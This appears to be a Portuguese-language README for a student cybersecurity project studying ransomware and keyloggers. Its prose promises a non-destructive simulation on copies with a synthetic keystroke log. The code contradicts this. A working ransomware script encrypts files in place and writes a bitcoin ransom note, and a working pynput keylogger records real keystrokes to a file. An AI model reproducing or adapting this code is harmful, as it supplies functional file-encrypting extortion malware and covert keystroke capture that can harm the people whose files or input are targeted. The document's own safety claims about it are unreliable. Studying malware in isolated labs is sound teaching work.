# Ciberseguran-a_Projeto_Final

Objetivo:
Estudar comportamento de ransomware e keylogger de forma segura, emular seus efeitos apenas sobre arquivos de teste,
e documentar medidas de defesa. Produzir relatórios, scripts de detecção e recomendações.

Ambiente seguro
Antes de qualquer experimento:
•	Use uma máquina virtual (VM) isolada — por exemplo: VirtualBox ou VMware.
•	Faça snapshot da VM antes de começar. Nunca execute em sua máquina principal.
•	Desconecte a VM da internet ou use uma rede interna controlada.
•	Trabalhe com arquivos de teste que você mesmo criou (nenhum dado real).
•	Tenha um plano de restauração (backup e snapshot).
•	Se for em ambiente institucional, obtenha autorização por escrito.

Simulação segura — Ransomware
Demonstrar o fluxo de um ataque (identificação de arquivos-alvo, “criptação” simulada, nota de resgate),
sem modificar os arquivos originais e sem produção de chaves que possam ser usadas fora do ambiente.
Abordagem segura (duas opções — escolha uma):
Simulação não destrutiva (recomendada)
•	Crie um diretório com apenas arquivos de teste (.txt, .docx criados por você).
•	O script faz cópias desses arquivos para outro diretório encrypted_sim/.
•	Nas cópias, aplique uma transformação reversível e inócua exemplo codificar o conteúdo em um algoritmo simples apenas nas cópias, mantendo originais intactos.
•	Gerar um ficheiro NOTA_DE_RESCATE.txt dentro de encrypted_sim/ explicando que é simulação.
•	Ao final, o script fornece uma rotina de “descriptografia” que reconstrói as cópias originais a partir das cópias transformadas (demonstração reversível).
•	O script faz logs detalhados e pede confirmação antes de cada operação.
Por que isso é seguro: nada é removido ou modificado nos originais; transformação é reversível; uso limitado a arquivos de teste.

Simulação segura — Keylogger
A captura de teclas do sistema é uma ação claramente maliciosa quando feita sem consentimento.
Simular um keylogger com dados sintéticos
•	Gere automaticamente um arquivo de log com entradas que imitam teclas pressionadas (por exemplo, leia uma lista de frases e escreva-as com timestamps).
Assim você estuda formato e análise de logs sem capturar nada real.

Exercícios práticos (Ransomware)

Para CRIPTOGRAFAR o arquivo siga os seguintes passos:

from cryptography.fernet import Fernet
import os

# 1 Gerar uma chave de criptografia e salvar
def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

# 2. Carregar a chave salva
def carregar_chave():
    return open("chave.key", "rb").read()

#3. Criptografar um único arquivo
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)

#4. Encontrar arquivos para criptografar
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

#5. Mensagem de resgate
def criar_mensagem_resgate():
    with open("LEIA ISSO.txt", "w") as f:
        f.write("Seus arquivos foram criptografados!\n")
        f.write("Envie 1 bitcoin para o endereço X e envie o comprovante!\n")
        f.write("Depois disso, enviaremos a chave para você recuoerar seus dados")
    
#6. Execução principal
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Ransoware executado! Arquivos criptografados!")

if __name__=="__main__":
    main()


Para DESCRIPTOGRAFAR o arquivo siga os seguintes passos:

from cryptography.fernet import Fernet
import os

def carregar_chave():
    return open("chave.key").read()

def descriptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
        dados_descriptografados = f.decrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_descriptografados)

def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

def main():
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        descriptografar_arquivo(arquivo, chave)
    print("Arquivos restaurados com sucesso")

if __name__ == "__main__":
    main()



Exercício prático (Keylogger)

Instalar a biblioteca no Python pynput, no powershell digitar pip install pynput

from pynput import keyboard

IGNORAR = {

    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l, 
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd

}

def on_press(key):
    try:
        with open("log.txt", "a", encoding="utf-8") as f:
            f.write(key.char)
            
    except AttributeError:
        with open("log.txt", "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ") 
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write(" ")
            elif key == keyboard.Key.esc:
                f.write(" [ESC] ")
            elif key in IGNORAR:
                pass
            else:
                f.write(f"[{key}] ")

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
